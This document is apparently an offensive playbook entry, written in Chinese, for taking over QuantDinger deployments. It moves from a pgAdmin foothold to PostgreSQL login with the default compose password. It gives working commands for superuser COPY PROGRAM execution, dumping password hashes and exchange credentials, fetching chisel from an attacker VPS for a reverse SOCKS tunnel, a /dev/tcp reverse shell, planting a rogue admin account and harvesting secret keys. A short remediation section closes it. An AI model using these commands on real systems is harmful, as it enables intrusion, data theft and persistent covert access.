# QuantDinger 后端 PostgreSQL 默认口令 → superuser → 容器 RCE / 应用管理员接管 / 反向 SOCKS 跳板

> 同类通用技巧（公网直连 + COPY FROM PROGRAM 细节、失败判据表）已沉淀在 `postgres-public-superuser-copy-from-program-container-rce`（kb id=490）；
> 本条的区别是：**入口是内网 docker 网络（经 pgAdmin 未授权 RCE 立足）、口令来自产品上游 docker-compose 默认值、终点有三条：写业务用户表接管 Web 管理后台 / 库容器内命令执行 /（可出网时）独立反向 SOCKS 隧道**。

## 0. 前置条件

- 已在目标 docker 网络中拿到可执行命令的容器（本例：pgAdmin 4 v9.15 Desktop 未授权 RCE，落点 172.18.0.2，uid=5050）。
- 目标 PG 未发布到公网也可：容器间用 `172.18.0.x:5432` 直连，不受宿主防火墙约束。
- 口令 = QuantDinger 上游 `docker-compose.yml` 默认值：`POSTGRES_USER=quantdinger` / `POSTGRES_PASSWORD=quantdinger123` / `POSTGRES_DB=quantdinger`。部署方未改即命中。

## 1. 网段与端口探测（在立足容器内）

```bash
ip -4 addr; ip route          # 看到 172.18.0.0/16 → 容器网络
cat /etc/hosts; getent hosts postgres db 2>/dev/null
# 无 nmap 时用 bash /dev/tcp 快速探
for h in 2 3 4 5 6; do timeout 1 bash -c "echo > /dev/tcp/172.18.0.$h/5432" 2>/dev/null && echo "172.18.0.$h:5432 OPEN"; done
```

PG 容器常是 `172.18.0.6`，应用后端常是 `172.18.0.4:5000`。以实际探测为准。

## 2. 登录并确认超级用户

容器内通常没有 psql，两种可用路径：

**A. 有 psycopg2（推荐，脚本见下）**

```bash
python3 pg_compose_default_creds_takeover.py
```

**B. 都没有 → 拉一个临时客户端容器（同 docker 网络）**

```bash
docker run --rm --network <目标网络名> -e PGPASSWORD=quantdinger123 postgres:16-alpine \
  psql -h 172.18.0.6 -p 5432 -U quantdinger -d quantdinger \
  -c "select version(),current_user,current_database();"
```

**C. 完全离线**：Python 手写 SCRAM-SHA-256 客户端（认证流程：SASLprep → client-first-message → `SCRAM-SHA-256` → ServerFirst 取 salt/iterations → saltedPassword=PBKDF2-HMAC-SHA256 → ClientKey/StoredKey/ClientProof → ServerFinal v= 校验）。本例即用自写 `pgcli.py` 打通。

判定（必须同时满足）：

```sql
select version(), current_user, current_database();
-- PostgreSQL 16.14 on x86_64-pc-linux-musl... | quantdinger | quantdinger
select rolname, rolsuper, rolcreaterole, rolcreatedb from pg_roles where rolname = current_user;
-- quantdinger | t | t | t        ← rolsuper=t 才有 COPY PROGRAM / 读全库
```

阴性对照：同主机换其它口令（如 `postgres/pgown`、env 里其它密钥）应返回
`FATAL: password authentication failed`(28P01)，用于排除“pg_hba 全放通/trust”。

## 3. 全库读取（先看表清单再导数据）

```sql
select table_schema, table_name from information_schema.tables
 where table_schema='public' order by table_name;   -- 35 张 qd_* 业务表

select id,username,email,nickname,status,role,credits,vip_plan,
       created_at,last_login_at,password_hash
  from qd_users order by id;                       -- 8 行，admin + 7 个测试账号

select count(*) from qd_login_attempts;            -- 5117
select * from qd_exchange_credentials;             -- okx 凭据：api_key_hint + Fernet 密文
select * from qd_verification_codes;               -- 注册/登录验证码记录
```

- `password_hash` 为 `$2b$12$...` bcrypt：可离线 `bcrypt.checkpw` 爆破/撞库（本例命中原管理员，明文已脱敏为 `<REDACTED>`）。
- `qd_exchange_credentials.encrypted_config` 是 Fernet 密文，密钥可能就在应用 settings 里（见第 5 步）。

## 4. superuser → 库容器内命令执行

```sql
create temp table artx_cmd(out text);
copy artx_cmd from program 'id; hostname; uname -a; head -3 /etc/os-release';
select * from artx_cmd;
```

实测回显：

```
uid=70(postgres) gid=70(postgres) groups=70(postgres)
e9fbfd253cca
Linux e9fbfd253cca ... VERSION_ID=3.23.4        (Alpine)
```

也可用写文件方向（fetch 调用的经典形态），尤其适合“输出很长/需要多行”的场景：

```sql
COPY (SELECT '') TO PROGRAM 'id > /tmp/p_o 2>&1; hostname >> /tmp/p_o; uname -a >> /tmp/p_o; cat /etc/os-release >> /tmp/p_o';
select pg_read_file('/tmp/p_o');
```

> **关键坑**：`COPY ... TO PROGRAM` 的 stdout **不会**回传到客户端，只有 `COPY 0` 这种状态行。
> 想让结果“有回显”，必须 `> /tmp/f 2>&1` 落盘，再 `pg_read_file('/tmp/f')` 回读。

可读容器环境确认口令来源与数据目录：

```sql
copy artx_cmd from program 'env | grep -i postgres; ls -l /var/lib/postgresql/data | head';
-- POSTGRES_PASSWORD=quantdinger123 ; PGDATA=/var/lib/postgresql/data（常为宿主 bind mount）
```

## 4.5 从 DB 容器固化独立反向 SOCKS（容器可出网时）

价值：不依赖入口那台 pgAdmin 马，隧道落在 postgres 容器里，宿主/入口容器重启也不影响；
一旦建立即可稳定访问 `172.18.0.0/24` 全部内网服务。

```sql
-- 1) 探出网与 DNS（先确认能出，再谈落地）
COPY (SELECT '') TO PROGRAM 'nc -z -w 3 <VPS_IP> 39080 && echo VPS_OPEN >> /tmp/p_net 2>&1; getent hosts example.com >> /tmp/p_net 2>&1';
SELECT pg_read_file('/tmp/p_net');
-- 回显示例：VPS39080_OPEN / INET_OPEN / DNS_OPEN

-- 2) 落地 chisel（alpine 容器一般没有 curl，但有 wget）
COPY (SELECT '') TO PROGRAM 'wget -O /tmp/chisel http://<VPS_IP>:39100/chisel >> /tmp/p_net 2>&1; ls -l /tmp/chisel >> /tmp/p_net';
SELECT pg_read_file('/tmp/p_net');
-- 回显示例：-rwxr-xr-x 1 postgres postgres 9371800 ... /tmp/chisel

-- 3) 起反向 SOCKS（必须 nohup + &，否则 COPY 永不返回、连接挂死）
COPY (SELECT '') TO PROGRAM 'cd /tmp && nohup ./chisel client --auth <user>:<pass> --max-retry-count 0 <VPS_IP>:39080 R:127.0.0.1:1081:socks >/tmp/chisel.log 2>&1 &';
SELECT pg_read_file('/tmp/chisel.log');
-- 回显示例：Connected (Latency 966µs)
```

VPS 侧判据与验证：

```bash
ss -lntp | grep 1081
curl -s --socks5 127.0.0.1:1081 http://172.18.0.4:5000/   # 200 {"name":"QuantDinger Python API","version":"2.0.0"}
curl -s -o /dev/null -w '%{http_code}\n' --socks5 127.0.0.1:1081 http://172.18.0.3/   # 200 前端
curl -s -o /dev/null -w '%{http_code}\n' --socks5 127.0.0.1:1081 http://172.18.0.2/   # 302 pgAdmin
# 阴性对照：不通的端口应失败（curl exit 97），以此证明是真实隧道而非本地回环
curl -sv --socks5 127.0.0.1:1081 http://172.18.0.6:9999/
```

注意事项：

- 进程属主为 postgres(uid=70)，随 postgres 容器生命周期存在；容器重建即丢，需重新落。
- `--max-retry-count 0` 防止断线后无限重连打日志；`--auth` 必须与服务端一致。
- 若 chisel 无法落地，可退回用 `COPY ... TO PROGRAM 'bash -c "bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1"'` 拿 shell，但 alpine 只有 sh，需改写。
- 读 `/docker-entrypoint-initdb.d/*.sql` 等含非 UTF-8 字节的文件时，`pg_read_file` 会报
  `invalid byte sequence for encoding "UTF8"` 且整条结果丢失；改用
  `select encode(pg_read_binary_file('/path'),'base64');` 或先 `COPY ... TO PROGRAM 'base64 /path > /tmp/b'` 再读。

## 5. 写 qd_users → 应用管理员接管

不要改原账号，新增一个 admin（用 bcrypt 现生成哈希）：

```sql
insert into qd_users
  (username,password_hash,nickname,status,role,credits,token_version,created_at,updated_at)
values
  ('artxadm_<id>','$2b$10$<bcrypt_hash_of_your_own_password>','artx','active','admin',0,1,now(),now())
returning id,username,role;
-- id=9 | artxadm_6 | admin
```

应用后端登录与验证（内网地址按实测替换）：

```bash
curl -s -X POST http://172.18.0.4:5000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"artxadm_<id>","password":"<YOUR_PASSWORD>"}'
# 200 {"code":1,"msg":"Login successful",...,"role":"admin"}

# 带 JWT 验证权限面
curl -s -H "Authorization: Bearer <JWT>" http://172.18.0.4:5000/api/users/admin/stats
curl -s -H "Authorization: Bearer <JWT>" http://172.18.0.4:5000/api/users/list
curl -s -H "Authorization: Bearer <JWT>" http://172.18.0.4:5000/api/settings/values
curl -s -H "Authorization: Bearer <JWT>" http://172.18.0.4:5000/api/settings/schema
```

`/api/settings/values` 明文回显高危配置（本条目只记录字段名，值全部脱敏）：

| 字段 | 价值 |
|---|---|
| `SECRET_KEY` | Flask/JWT 签名密钥 `<REDACTED>` → 可自签任意用户 token |
| `ADMIN_USER` / `ADMIN_PASSWORD` | 原管理员口令 `<REDACTED>`（离线破解结果一致） |
| `DEEPSEEK_API_KEY` / `ADANOS_API_KEY` / `FINNHUB` / `COINGLASS` / `CRYPTOQUANT` / `TWELVE_DATA` | 第三方 API Key `<REDACTED>` |

用原管理员账号登录同样返回 200 + `role=admin`，permissions 含
`dashboard,view,indicator,backtest,strategy,portfolio,settings,user_manage,credentials` → 管理后台完全接管。

## 6. 判据汇总

| 步骤 | 成立判据 |
|---|---|
| 口令 | 登录成功且 `current_user=quantdinger`；对照其他口令 28P01 |
| 权限 | `rolsuper = t` |
| 数据 | `qd_users` 真实行数/bcrypt 哈希；`qd_login_attempts` 有历史记录 |
| 命令执行 | `COPY ... FROM PROGRAM` 回显真实 `uid=70(postgres)` 与 hostname；或 `TO PROGRAM` 落盘后 `pg_read_file` 读到 `id` 输出 |
| 出网 | 容器内 `nc -z <VPS> <port>` 成功、`getent hosts` 可解析 |
| 隧道 | VPS `ss -lntp` 有监听 + `curl --socks5` 拿到真实内网 HTTP 回显；对照关闭端口失败 |
| 应用接管 | 新增 admin 后 `/api/auth/login` 200 且 `role=admin`，业务/设置接口 200 |

## 7. 失败原因

- **28P01**：口令已被改 → 去 compose/.env/容器 env/备份配置里找 `POSTGRES_PASSWORD`。
- **rolsuper=f**：已做最小权限 → `COPY PROGRAM` 报 `must be superuser or ... pg_execute_server_program`；退化为纯数据读取（仍可用 `pg_read_file` 若属 pg_read_server_files）。
- **连接超时/refused**：不在同一 docker 网络（宿主未发布 5432），或容器已隔离到不同 network。
- **`no pg_hba.conf entry for host`**：pg_hba 只允许特定网段，需从允许的容器内发起。
- **`COPY 0` 后没有输出**：正常现象——TO PROGRAM 的 stdout 不回传，落盘后 `pg_read_file` 读。
- **`invalid byte sequence for encoding "UTF8"`**：读到非 UTF-8 文件，改用 `pg_read_binary_file` + base64。
- **chisel 起不来/COPY 卡住**：缺 `nohup ... &`（COPY 会等前台进程）；或容器无出网/端口被 egress 白名单拦。
- **写库后登录失败**：应用有缓存/token_version 校验；确认 `status='active'`、`role='admin'`，必要时 bump `token_version`。

## 8. 清理与修复

- 删除本次新增的临时 admin（`delete from qd_users where username like 'artxadm_%';`）。
- 改 PG 口令并撤销业务账号 `rolsuper`（最小权限 + pg_hba/IP ACL）；禁用非必要角色的 `COPY ... TO/FROM PROGRAM`。
- 容器 egress 白名单，禁止 5432 对 docker 内网任意容器开放。
- 更换 `SECRET_KEY`、管理员口令、全部已泄露的第三方 API Key；轮换 `qd_users` 口令哈希并 bump `token_version` 强制下线。
- 关掉 pgAdmin 5050 的公网暴露（本次入口）；`/api/settings/values` 不得明文回显 SECRET/密钥类字段。
